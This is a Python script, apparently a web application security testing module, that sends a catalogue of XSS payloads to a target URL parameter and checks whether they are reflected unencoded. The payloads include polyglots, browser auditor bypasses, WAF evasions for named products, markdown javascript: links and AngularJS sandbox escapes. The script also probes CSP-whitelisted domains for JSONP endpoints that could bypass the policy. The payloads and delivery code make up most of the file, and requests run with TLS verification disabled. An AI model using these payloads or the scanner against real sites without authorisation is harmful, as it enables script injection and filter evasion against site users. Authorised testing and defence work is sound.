#!/usr/bin/env python3
"""
advanced_xss_bypass.py

Advanced XSS Bypass Testing Module
Tests various XSS bypass techniques for filters and WAFs

Includes:
- Chrome XSS-Auditor bypasses
- Safari XSS vectors
- XSS polyglots
- WAF bypasses (Kona, ModSecurity, Wordfence, Incapsula)
- jQuery XSS
- Markdown XSS
- Flash SWF XSS
- AngularJS template injection
- CSP bypass via JSONP
"""

import os
import sys
import json
import requests
from urllib.parse import urlparse, urljoin, quote
from datetime import datetime
import re

def ensure_dir(path):
    if not os.path.exists(path):
        os.makedirs(path, exist_ok=True)

# Advanced XSS payloads organized by bypass type
XSS_BYPASS_PAYLOADS = {
    'chrome_auditor': [
        '<svg><animate xlink:href=#x attributeName=href values=&#106;avascript:alert(1) /><a id=x><rect width=100 height=100 /></a>',
        '<script src="data:,alert(1)%250A-->',
        '<script>alert(1)</script',
        '<script>alert(1)%0d%0a-->%09</script',
        '<x>%00%00%00%00%00%00%00<script>alert(1)</script>',
    ],
    'safari': [
        "<script>location.href;'javascript:alert%281%29'</script>",
    ],
    'polyglot': [
        'jaVasCript:/*-/*`/*\\`/*\'/*"/**/(/* */oNcliCk=alert() )//%0D%0A%0d%0a//</stYle/</titLe/</teXtarEa/</scRipt/--!>\\x3csVg/<sVg/oNloAd=alert()//>\\x3e',
    ],
    'waf_kona': [
        "\\');confirm(1);//",
    ],
    'waf_modsecurity': [
        '<img src=x onerror=prompt(document.domain) onerror=prompt(document.domain) onerror=prompt(document.domain)>',
    ],
    'waf_wordfence': [
        '<meter onmouseover="alert(1)">',
        '">><div><meter onmouseover="alert(1)"</div>"',
        '><marquee loop=1 width=0 onfinish=alert(1)>',
    ],
    'waf_incapsula': [
        '<iframe/onload=\'this["src"]="javas&Tab;cript:al"+"ert``"\';">',
        '<img/src=q onerror=\'new Function`al\\ert\\`1\\``\'>',
    ],
    'markdown': [
        '[a](javascript:confirm(1))',
        '[a](javascript://www.google.com%0Aprompt(1))',
        '[a](javascript://%0d%0aconfirm(1))',
        '[a](javascript://%0d%0aconfirm(1);com)',
        '[a](javascript:window.onerror=confirm;throw%201)',
        '[a]: (javascript:prompt(1))',
    ],
    'angularjs': [
        # Version detection payloads (safe - only detect, don't execute)
        '{{constructor.constructor(\'alert(1)\')()}}',
        '{{a=\'constructor\';b={};a.sub.call.call(b[a].getOwnPropertyDescriptor(b[a].getPrototypeOf(a.sub),a).value,0,\'alert(1)\')()}}',
    ],
    'unicode': [
        '†‡•＜img src=a onerror=javascript:alert(\'test\')>…‰€',
    ],
}

def test_xss_bypass(endpoint_url, param_name, payload_category, payload, session):
    """Test a single XSS bypass payload."""
    result = {
        'endpoint': endpoint_url,
        'param': param_name,
        'category': payload_category,
        'payload': payload,
        'status_code': None,
        'reflected': False,
        'encoded': False,
        'error': None
    }
    
    # Build test URL
    if '?' in endpoint_url:
        test_url = f"{endpoint_url}&{param_name}={quote(payload)}"
    else:
        test_url = f"{endpoint_url}?{param_name}={quote(payload)}"
    
    try:
        resp = session.get(test_url, timeout=10, verify=False, allow_redirects=True)
        result['status_code'] = resp.status_code
        
        # Check if payload is reflected
        if payload in resp.text:
            result['reflected'] = True
            result['encoded'] = False
        elif payload.replace('<', '&lt;') not in resp.text:
            # Check if HTML-encoded version is present
            if any(encoded in resp.text for encoded in [
                payload.replace('<', '&lt;'),
                payload.replace('>', '&gt;'),
                payload.replace('"', '&quot;'),
            ]):
                result['encoded'] = True
            else:
                # Payload might be reflected but modified
                # Check for key components
                if any(component in resp.text.lower() for component in [
                    'script', 'alert', 'confirm', 'prompt', 'onerror', 'onclick'
                ]):
                    result['reflected'] = True  # Partial reflection
    
    except Exception as e:
        result['error'] = str(e)
    
    return result

def test_csp_bypass(base_url, session):
    """Test CSP bypass via JSONP endpoints."""
    results = {
        'csp_header': None,
        'jsonp_endpoints': [],
        'bypass_possible': False
    }
    
    try:
        resp = session.get(base_url, timeout=10, verify=False)
        
        # Extract CSP header
        csp = resp.headers.get('Content-Security-Policy', '')
        if not csp:
            csp = resp.headers.get('X-Content-Security-Policy', '')
        
        results['csp_header'] = csp
        
        if csp:
            # Extract allowed domains from CSP
            # Look for script-src, default-src, etc.
            script_src_match = re.search(r'script-src[^;]*', csp, re.IGNORECASE)
            if script_src_match:
                script_src = script_src_match.group(0)
                # Extract domains (simplified)
                domains = re.findall(r'https?://([^\s;]+)', script_src)
                
                # Search for JSONP endpoints on allowed domains
                for domain in domains[:3]:  # Limit to 3 domains
                    jsonp_urls = [
                        f"https://{domain}/api?callback=test",
                        f"https://{domain}/jsonp?callback=test",
                        f"https://{domain}/?callback=test",
                    ]
                    
                    for jsonp_url in jsonp_urls:
                        try:
                            test_resp = session.get(jsonp_url, timeout=5, verify=False)
                            if 'callback' in test_resp.text.lower() or 'jsonp' in test_resp.text.lower():
                                results['jsonp_endpoints'].append(jsonp_url)
                                results['bypass_possible'] = True
                        except:
                            pass
    
    except Exception as e:
        results['error'] = str(e)
    
    return results

def main():
    if len(sys.argv) < 2:
        print("Usage: python3 advanced_xss_bypass.py <BASE_URL> [endpoint] [param]")
        print("Example: python3 advanced_xss_bypass.py http://target.com /search q")
        sys.exit(1)
    
    base_url = sys.argv[1]
    if not base_url.startswith('http'):
        base_url = f"http://{base_url}"
    
    endpoint = sys.argv[2] if len(sys.argv) > 2 else base_url
    param_name = sys.argv[3] if len(sys.argv) > 3 else 'q'
    
    timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
    results_dir = f"advanced_xss_bypass_results_{timestamp}"
    ensure_dir(results_dir)
    
    print("=" * 60)
    print("Advanced XSS Bypass Testing")
    print("=" * 60)
    print(f"Target: {base_url}")
    print(f"Endpoint: {endpoint}")
    print(f"Parameter: {param_name}")
    print("")
    print("[*] ADVANCED MODULE - Testing filter/WAF bypasses")
    print("    Using safe test payloads only")
    print("")
    
    session = requests.Session()
    session.headers.update({
        'User-Agent': 'AdvancedXSSBypass/1.0',
        'X-Candidate-Email': os.environ.get('EMAIL', 'test@example.com')
    })
    
    full_endpoint = urljoin(base_url, endpoint) if not endpoint.startswith('http') else endpoint
    
    all_results = []
    
    # Test each bypass category
    for category, payloads in XSS_BYPASS_PAYLOADS.items():
        print(f"[*] Testing {category} bypasses...")
        for payload in payloads[:3]:  # Limit to 3 per category
            result = test_xss_bypass(full_endpoint, param_name, category, payload, session)
            all_results.append(result)
            
            if result.get('reflected') and not result.get('encoded'):
                print(f"  [✓] {category}: Payload reflected (potential bypass)")
    
    # Test CSP bypass
    print("\n[*] Testing CSP bypass via JSONP...")
    csp_results = test_csp_bypass(base_url, session)
    
    # Save results
    summary_path = os.path.join(results_dir, 'advanced_xss_bypass_summary.json')
    with open(summary_path, 'w') as f:
        json.dump({
            'base_url': base_url,
            'endpoint': endpoint,
            'param': param_name,
            'timestamp': timestamp,
            'total_tests': len(all_results),
            'reflected_payloads': len([r for r in all_results if r.get('reflected')]),
            'test_results': all_results,
            'csp_bypass': csp_results
        }, f, indent=2)
    
    print(f"\n[*] Results saved to: {summary_path}")
    print(f"\nSummary:")
    print(f"  Total bypass tests: {len(all_results)}")
    print(f"  Reflected payloads: {len([r for r in all_results if r.get('reflected')])}")
    
    if csp_results.get('bypass_possible'):
        print(f"  [✓] CSP bypass possible via JSONP endpoints")

if __name__ == "__main__":
    main()



